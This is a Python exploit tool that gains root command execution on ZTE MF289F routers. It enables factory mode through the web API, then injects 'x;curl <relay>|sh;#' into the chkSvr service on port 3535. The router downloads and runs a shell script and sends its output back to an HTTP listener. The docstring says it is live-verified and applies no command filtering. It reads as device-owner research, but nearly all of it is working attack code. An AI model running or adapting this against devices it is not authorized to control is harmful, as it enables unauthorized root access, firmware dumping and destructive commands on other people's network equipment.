#!/usr/bin/env python3
"""Run one command as root on a live ZTE MF289F via chkSvr TCP 3535.

If TCP 3535 is closed in normal mode (fac_mode=0), factory mode is enabled
automatically via the stock web API (CHANGE_MODE) without rebooting.
The command runs on the router through chkSvr opcode 0xd1, and its combined
stdout/stderr is streamed through a temporary HTTP listener on this PC, or
optionally through an SSH relay host. Nothing is installed on the router or
relay.

Live-verified on Vodafone DE MF289F Ver.A(T2), CR_VDFDEMF289FV1.0.0B08; other
builds log a warning and continue. This helper provides no command filtering:
destructive commands remain possible.
"""

import argparse
import hashlib
import json
import re
import secrets
import shlex
import subprocess
import sys
from pathlib import Path

DEFAULT_ROUTER = "192.168.0.1"
DEFAULT_CHK_PORT = 3535
HELPER_ERROR = 125

REMOTE_RUNNER = r'''
import hashlib
import json
import re
import shlex
import socket
import sys
import threading
import time
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROUTER = __ROUTER__
LOCAL_IP = __LOCAL_IP__
CHK_PORT = __CHK_PORT__
TIMEOUT = __TIMEOUT__
COMMAND = __COMMAND__
TOKEN = __TOKEN__
COMBINE_STDERR = __COMBINE_STDERR__
EXPECTED_ROUTER_IP = socket.gethostbyname(ROUTER)
state_lock = threading.Lock()
results = {
    "pending": b"",
    "size": 0,
    "sha256": hashlib.sha256(),
    "command_rc": None,
    "get_seen": False,
    "put_seen": False,
}

_CMD_LINE = (
    "sh -c " + shlex.quote(COMMAND) + ("\n" if COMBINE_STDERR else " 2>/dev/null\n")
)
_GROUP_END = "} 2>&1 | " if COMBINE_STDERR else "} | "
SCRIPT = (
    "PATH=/sbin:/usr/sbin:/bin:/usr/bin; export PATH\n"
    "{\n"
    + _CMD_LINE
    + "rc=$?\n"
    "printf '\\n" + TOKEN + "%d\\n' \"$rc\"\n"
    + _GROUP_END
    + "curl --silent --show-error -H " + shlex.quote("X-MF289F-Token: " + TOKEN) + " -T- http://__RELAY_URL__/result\n"
).encode()


class Handler(BaseHTTPRequestHandler):
    def _valid_remote(self):
        return self.client_address[0] == EXPECTED_ROUTER_IP

    def do_GET(self):
        if not self._valid_remote():
            self.send_error(403)
            return
        if self.path != "/":
            self.send_error(404)
            return
        with state_lock:
            if results["get_seen"]:
                self.send_error(409)
                return
            results["get_seen"] = True
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(SCRIPT)))
        self.end_headers()
        self.wfile.write(SCRIPT)

    def emit(self, data):
        if not data:
            return
        results["size"] += len(data)
        results["sha256"].update(data)
        sys.stdout.buffer.write(data)

    def receive(self, data):
        results["pending"] += data
        if len(results["pending"]) > 128:
            output = results["pending"][:-128]
            results["pending"] = results["pending"][-128:]
            self.emit(output)

    def finish_output(self):
        marker = rb"\n" + re.escape(TOKEN.encode()) + rb"([0-9]{1,3})\n$"
        match = re.search(marker, results["pending"])
        if not match:
            raise IOError("command status trailer missing or damaged")
        self.emit(results["pending"][:match.start()])
        results["pending"] = b""
        results["command_rc"] = int(match.group(1))
        sys.stdout.buffer.flush()

    def do_PUT(self):
        if not self._valid_remote():
            self.send_error(403)
            return
        if self.path != "/result":
            self.send_error(404)
            return
        if self.headers.get("X-MF289F-Token") != TOKEN:
            self.send_error(403)
            return
        with state_lock:
            if results["put_seen"]:
                self.send_error(409)
                return
            results["put_seen"] = True
        transfer = self.headers.get("Transfer-Encoding", "").lower()
        if transfer == "chunked":
            while True:
                line = self.rfile.readline(1024)
                if not line:
                    raise IOError("EOF in chunk header")
                chunk_size = int(line.split(b";", 1)[0].strip(), 16)
                if chunk_size == 0:
                    while self.rfile.readline(1024) not in (b"\r\n", b"\n", b""):
                        pass
                    break
                remaining = chunk_size
                while remaining:
                    data = self.rfile.read(min(262144, remaining))
                    if not data:
                        raise IOError("EOF in chunk")
                    self.receive(data)
                    remaining -= len(data)
                if self.rfile.read(2) != b"\r\n":
                    raise IOError("bad chunk terminator")
        else:
            remaining = int(self.headers.get("Content-Length", "-1"))
            if remaining < 0:
                raise IOError("neither Content-Length nor chunked encoding")
            while remaining:
                data = self.rfile.read(min(262144, remaining))
                if not data:
                    raise IOError("EOF in Content-Length body")
                self.receive(data)
                remaining -= len(data)
        self.finish_output()
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, fmt, *args):
        pass


def router_source_ip():
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.connect((ROUTER, 80))
        return sock.getsockname()[0]


def frame(payload, command=0xD1):
    request = bytes([command]) + payload + b"\0"
    return request.ljust(2049, b"\0")


def chk_request(payload, command=0xD1):
    with socket.create_connection((ROUTER, CHK_PORT), 5) as sock:
        sock.settimeout(TIMEOUT)
        start = time.monotonic()
        sock.sendall(frame(payload, command))
        response = bytearray()
        while len(response) < 1025:
            chunk = sock.recv(1025 - len(response))
            if not chunk:
                break
            response.extend(chunk)
        return time.monotonic() - start, bytes(response)


def read_parameter(name):
    _, response = chk_request(name, 0xE6)
    if len(response) != 1025 or response[0] != 0xE6:
        raise IOError("invalid chkSvr parameter response")
    return response[0x81:0x101].split(b"\0", 1)[0]


def enable_factory_mode():
    base = "http://" + ROUTER
    referer = base + "/index.html"
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def goform_get(cmd):
        url = base + "/goform/goform_get_cmd_process?isTest=false&cmd=" + urllib.parse.quote(cmd)
        req = urllib.request.Request(url, headers={"Referer": referer})
        with opener.open(req, timeout=5) as resp:
            data = json.loads(resp.read(65536).decode("utf-8", "replace"))
        val = str(data.get(cmd, "")).strip()
        if not val:
            raise IOError("missing %s in stock web API response" % cmd)
        return val

    wa_inner = goform_get("wa_inner_version")
    cr_version = goform_get("cr_version")
    rd = goform_get("RD")
    inner = hashlib.md5((wa_inner + cr_version).encode("utf-8")).hexdigest()
    ad = hashlib.md5((inner + rd).encode("utf-8")).hexdigest()
    body = ("isTest=false&goformId=CHANGE_MODE&change_mode=1&AD=" + urllib.parse.quote(ad)).encode("ascii")
    req = urllib.request.Request(
        base + "/goform/goform_set_cmd_process",
        data=body,
        headers={
            "Referer": referer,
            "Content-Type": "application/x-www-form-urlencoded",
        },
        method="POST",
    )
    with opener.open(req, timeout=5) as resp:
        data = json.loads(resp.read(65536).decode("utf-8", "replace"))
    if data.get("result") != "success":
        raise IOError("CHANGE_MODE returned unexpected result: %r" % (data.get("result"),))


def read_cr_version_with_auto_factory():
    try:
        return read_parameter(b"cr_version")
    except OSError:
        enable_factory_mode()
        print("FACTORY_MODE_ENABLED=1", file=sys.stderr, flush=True)
        deadline = time.monotonic() + 6.0
        last_err = None
        while True:
            try:
                return read_parameter(b"cr_version")
            except OSError as exc:
                last_err = exc
                if time.monotonic() >= deadline:
                    raise IOError("factory mode enabled, but chkSvr did not start in time: %s" % last_err)
                time.sleep(0.25)


HTTP_PORT = 0
relay_ip = LOCAL_IP if LOCAL_IP else router_source_ip()
server = ThreadingHTTPServer((relay_ip, HTTP_PORT), Handler)
HTTP_PORT = server.server_address[1]
SCRIPT = SCRIPT.replace(b"__RELAY_URL__", (relay_ip + ":" + str(HTTP_PORT)).encode())
thread = threading.Thread(target=server.serve_forever, daemon=True)
thread.start()
print("RELAY_LISTEN=%s:%d" % (relay_ip, HTTP_PORT), file=sys.stderr, flush=True)
try:
    firmware = read_cr_version_with_auto_factory()
    fw_text = firmware.decode("ascii", "replace")
    print("STOCK_FIRMWARE=" + fw_text, file=sys.stderr, flush=True)
    if firmware != b"CR_VDFDEMF289FV1.0.0B08":
        print(
            "WARNING: untested stock firmware %s (live-verified only on CR_VDFDEMF289FV1.0.0B08); continuing." % fw_text,
            file=sys.stderr,
            flush=True,
        )
    payload = ("x;curl " + relay_ip + ":" + str(HTTP_PORT) + "|sh;#").encode()
    if len(b"dd if=/dev/mtd6 of=/var/dump.bin bs=" + payload) > 79:
        raise ValueError("exploit payload exceeds chkSvr command buffer")
    elapsed, response = chk_request(payload)
    if len(response) != 1025 or response[0] != 0xD1:
        raise IOError("invalid chkSvr response")
    if response[1] != 0:
        raise IOError("chkSvr command transport failed with status %#x" % response[1])
    if results["command_rc"] is None:
        raise IOError("router command did not return a status")
    print("CHKSVR_STATUS=0", file=sys.stderr)
    print("ELAPSED=%.3f" % elapsed, file=sys.stderr)
    print("COMMAND_RC=%d" % results["command_rc"], file=sys.stderr)
    print("OUTPUT_SIZE=%d" % results["size"], file=sys.stderr)
    print("OUTPUT_SHA256=%s" % results["sha256"].hexdigest(), file=sys.stderr)
finally:
    server.shutdown()
    server.server_close()
    thread.join(timeout=2)
    print("RELAY_CLOSED=1", file=sys.stderr)
'''


def positive_timeout(value):
    timeout = int(value)
    if timeout <= 0:
        raise argparse.ArgumentTypeError("timeout must be positive")
    return timeout


def build_remote_runner(args, token):
    replacements = {
        "__ROUTER__": json.dumps(args.router),
        "__LOCAL_IP__": json.dumps(args.local_ip),
        "__CHK_PORT__": str(args.chk_port),
        "__TIMEOUT__": str(args.timeout),
        "__COMMAND__": json.dumps(args.command),
        "__TOKEN__": json.dumps(token),
        "__COMBINE_STDERR__": "False" if args.output else "True",
    }
    remote = REMOTE_RUNNER
    for placeholder, value in replacements.items():
        remote = remote.replace(placeholder, value)
    return remote


def extract(pattern, text, label):
    match = re.search(pattern, text, re.MULTILINE)
    if not match:
        raise RuntimeError(f"missing {label} in relay diagnostics")
    return match.group(1)


def run(args):
    if "\0" in args.command:
        raise RuntimeError("the router command cannot contain a NUL byte")
    remote = build_remote_runner(args, secrets.token_hex(16))
    if args.relay:
        command = [
            "ssh",
            "-o", "BatchMode=yes",
            "-o", "ConnectTimeout=10",
            args.relay,
            "python3 -c " + shlex.quote(remote),
        ]
    else:
        command = [sys.executable, "-c", remote]
    output_file = args.output.open("wb") if args.output else None
    sink = output_file if output_file else sys.stdout.buffer
    local_sha256 = hashlib.sha256()
    local_size = 0
    process = None
    try:
        process = subprocess.Popen(
            command,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        assert process.stdout is not None
        while True:
            data = process.stdout.read(262144)
            if not data:
                break
            local_size += len(data)
            local_sha256.update(data)
            sink.write(data)
            sink.flush()
        assert process.stderr is not None
        diagnostics = process.stderr.read().decode("utf-8", "replace")
        return_code = process.wait(timeout=10)
    finally:
        if process is not None and process.poll() is None:
            process.terminate()
            process.wait(timeout=5)
        if output_file:
            output_file.close()

    sys.stderr.write(diagnostics)
    if return_code != 0:
        raise RuntimeError(f"relay helper exited with status {return_code}")
    if "RELAY_CLOSED=1" not in diagnostics:
        raise RuntimeError("temporary relay listener did not close cleanly")

    remote_size = int(extract(r"^OUTPUT_SIZE=(\d+)$", diagnostics, "output size"))
    remote_sha256 = extract(r"^OUTPUT_SHA256=([0-9a-f]{64})$", diagnostics, "output SHA-256")
    command_rc = int(extract(r"^COMMAND_RC=(\d+)$", diagnostics, "command exit status"))
    if local_size != remote_size or local_sha256.hexdigest() != remote_sha256:
        raise RuntimeError(
            f"output integrity mismatch: local={local_size}/{local_sha256.hexdigest()} "
            f"remote={remote_size}/{remote_sha256}"
        )
    if not 0 <= command_rc <= 255:
        raise RuntimeError(f"invalid router command exit status {command_rc}")

    print(
        f"[mf289f] verified {local_size} output bytes; "
        f"sha256={local_sha256.hexdigest()}; command exit={command_rc}",
        file=sys.stderr,
    )
    return command_rc


def main():
    parser = argparse.ArgumentParser(
        description="Run one root command on a live MF289F directly or through an optional SSH relay.",
        epilog=(
            "Examples:\n"
            "  %(prog)s\n"
            "  %(prog)s 'uname -a; cat /proc/mtd'\n"
            "  %(prog)s 'cat /dev/mtdblock6' -o mtd06.bin\n"
            "  %(prog)s --relay <ssh-host> 'id'\n\n"
            "With no COMMAND, 'id' is executed. Output is binary-safe; diagnostics "
            "go to stderr. The remote command's exit status becomes this script's "
            "exit status. No command filtering is applied."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("command", nargs="?", default="id", help="shell command to run as root (default: id)")
    parser.add_argument("-o", "--output", type=Path, help="write binary-safe command stdout to this local file (stderr suppressed)")
    parser.add_argument("--router", default=DEFAULT_ROUTER, help=f"router LAN address (default: {DEFAULT_ROUTER})")
    parser.add_argument("--local-ip", default="", help="local PC LAN IPv4 for callbacks (default: auto-detect)")
    parser.add_argument("--chk-port", type=int, default=DEFAULT_CHK_PORT, help=f"chkSvr TCP port (default: {DEFAULT_CHK_PORT})")
    parser.add_argument("--relay", default="", help="optional SSH relay host alias; default is a direct connection from this PC")
    parser.add_argument("--timeout", type=positive_timeout, default=60, help="command/response timeout in seconds (default: 60)")
    args = parser.parse_args()
    try:
        return run(args)
    except (OSError, RuntimeError, subprocess.SubprocessError) as exc:
        print(f"[mf289f] helper error: {exc}", file=sys.stderr)
        return HELPER_ERROR


if __name__ == "__main__":
    raise SystemExit(main())
